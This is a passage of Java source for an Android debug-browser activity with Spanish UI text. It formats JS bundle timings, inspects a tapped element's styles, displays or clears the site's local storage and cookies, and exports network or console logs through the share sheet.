            jsPayloadLabels.clear();
            jsPayloadValues.clear();
            jsSinkResults = null;
            jsSinkFindings.clear();
            renderNow();
        });
    }

    private String formatJsBundles(String json) {
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            org.json.JSONArray items = data.optJSONArray("items");
            StringBuilder out = new StringBuilder();
            out.append("Bundles JS: ").append(data.optInt("count")).append("  •  Total: ").append(data.optDouble("totalKb")).append(" KB\n");
            if (items == null || items.length() == 0) return out.append("La página no cargó bundles JS detectables.").toString();
            out.append("Los más lentos:\n");
            org.json.JSONArray slowest = data.optJSONArray("slowest");
            if (slowest != null) {
                for (int i = 0; i < slowest.length(); i++) {
                    org.json.JSONObject item = slowest.optJSONObject(i);
                    if (item != null) out.append("• ").append(item.optInt("ms")).append(" ms  ").append(shortUrl(item.optString("url"))).append("\n");
                }
            }
            out.append("Todos:\n");
            for (int i = 0; i < items.length(); i++) {
                org.json.JSONObject item = items.optJSONObject(i);
                if (item != null) out.append("• ").append(item.optDouble("kb")).append(" KB  ").append(item.optInt("ms")).append(" ms  ").append(shortUrl(item.optString("url"))).append("\n");
            }
            return out.toString();
        } catch (Exception e) {
            return "No se pudo analizar los bundles: " + json;
        }
    }

    private String shortUrl(String url) {
        if (url == null) return "(sin URL)";
        int cut = url.indexOf('?');
        String clean = cut >= 0 ? url.substring(0, cut) : url;
        if (clean.length() > 80) return "…" + clean.substring(clean.length() - 79);
        return clean;
    }

    private void inspectTouchedElement() {
        float scale = webView.getScale() * getResources().getDisplayMetrics().density; float x = lastTouchX / scale; float y = lastTouchY / scale;
        String js = "(function(){var e=document.elementFromPoint(" + x + "," + y + ");if(!e)return 'No se encontró elemento';var s=getComputedStyle(e);return 'Etiqueta: '+e.tagName.toLowerCase()+'\\nSelector: '+(e.id?'#'+e.id:e.tagName.toLowerCase()+(e.className&&typeof e.className==='string'?'.'+e.className.trim().replace(/\\s+/g,'.'):''))+'\\nTexto: '+(e.innerText||e.textContent||'').trim().slice(0,300)+'\\nHTML: '+e.outerHTML.slice(0,1000)+'\\n\\nCSS calculado: color='+s.color+'; background='+s.backgroundColor+'; font='+s.font+'; display='+s.display+'; margin='+s.margin+'; padding='+s.padding;})()";
        webView.evaluateJavascript(js, value -> showResult("Elemento y estilos", unquote(value)));
    }
    private void inspectStorage() {
        webView.evaluateJavascript("(function(){function dump(s){var o={};for(var i=0;i<s.length;i++){var k=s.key(i);o[k]=s.getItem(k)}return o}return JSON.stringify({url:location.origin,local:dump(localStorage),session:dump(sessionStorage)})})()", value -> showResult("Almacenamiento del sitio", unquote(value)));
    }
    private void clearSiteData() {
        String pageUrl = webView.getUrl() == null ? "https://example.com" : webView.getUrl();
        String host = Uri.parse(pageUrl).getHost();
        webView.evaluateJavascript("try{localStorage.clear();sessionStorage.clear();'Almacenamiento borrado'}catch(e){e.message}", value -> {
            CookieManager cookies = CookieManager.getInstance();
            String cookieString = cookies.getCookie(pageUrl);
            if (cookieString != null) {
                for (String cookie : cookieString.split(";")) {
                    String name = cookie.split("=", 2)[0].trim();
                    cookies.setCookie(pageUrl, name + "=; Max-Age=0; Path=/; SameSite=Lax");
                }
            }
            cookies.flush();
            runOnUiThread(() -> { webView.reload(); Toast.makeText(this, "Datos locales y cookies accesibles del sitio borrados", Toast.LENGTH_SHORT).show(); addConsole("INFO", "Datos del sitio borrados: " + host, "inspector"); });
        });
    }
    private String unquote(String value) {
        if (value == null) return "(sin datos)";
        try { return new org.json.JSONTokener(value).nextValue().toString(); } catch (Exception e) { return value; }
    }
    private void showResult(String title, String value) {
        runOnUiThread(() -> new android.app.AlertDialog.Builder(this).setTitle(title).setMessage(value).setPositiveButton("Copiar", (d,w) -> { ClipboardManager cm=(ClipboardManager)getSystemService(CLIPBOARD_SERVICE); cm.setPrimaryClip(ClipData.newPlainText(title,value)); Toast.makeText(this,"Copiado",Toast.LENGTH_SHORT).show(); }).setNegativeButton("Cerrar",null).show());
    }
    private void clearRecords() {
        if (activePanel.equals("RED")) networkRecords.clear(); else consoleRecords.clear(); renderNow();
    }
    private void exportRecords() {
        List<String> records = activePanel.equals("RED") ? networkRecords : consoleRecords;
        StringBuilder out = new StringBuilder("URL: ").append(webView.getUrl()).append("\n\n");
        synchronized (records) {
            if (activePanel.equals("RED")) {
                // v3.3 (D): el registro exportado colapsa los recursos
                // estáticos igual que la vista, con contador por dominio.
                java.util.LinkedHashMap<String, Integer> collapsedByHost = new java.util.LinkedHashMap<>();
                int collapsed = 0;
                for (String record : records) {
                    if (isCollapsedNetworkEntry(record)) {
                        collapsed++;
                        String host = networkEntryHost(record);
                        Integer n = collapsedByHost.get(host);
                        collapsedByHost.put(host, (n == null ? 0 : n) + 1);
                    } else out.append(record).append("\n\n");
                }
                if (collapsed > 0) {
                    out.append("Recursos estáticos colapsados (no listados): ").append(collapsed).append("\n");
                    for (java.util.Map.Entry<String, Integer> e : collapsedByHost.entrySet()) out.append("• ").append(e.getValue()).append(" recursos estáticos colapsados (").append(e.getKey()).append(")\n");
                    out.append("\n");
                }
            } else {
                for (String record : records) out.append(record).append("\n\n");
            }
        }
        Intent intent = new Intent(Intent.ACTION_SEND); intent.setType("text/plain"); intent.putExtra(Intent.EXTRA_SUBJECT, "Debug Browser - " + activePanel); intent.putExtra(Intent.EXTRA_TEXT, out.toString()); startActivity(Intent.createChooser(intent, "Exportar registros"));
    }
    private Button button(String text) { Button b=new Button(this); b.setText(text); b.setTextColor(Color.WHITE); b.setBackgroundColor(Color.rgb(27, 42, 58)); b.setAllCaps(false); b.setPadding(0,0,0,0); return b; }
    private int dp(int value) { return (int)(value*getResources().getDisplayMetrics().density+0.5f); }
    @Override public void onBackPressed() { if (webView != null && webView.canGoBack()) webView.goBack(); else super.onBackPressed(); }
    @Override protected void onDestroy() { uiHandler.removeCallbacks(renderRunnable); renderPending = false; if (cdpNetworkClient != null) cdpNetworkClient.stop(); if (webView != null) webView.destroy(); super.onDestroy(); }
}
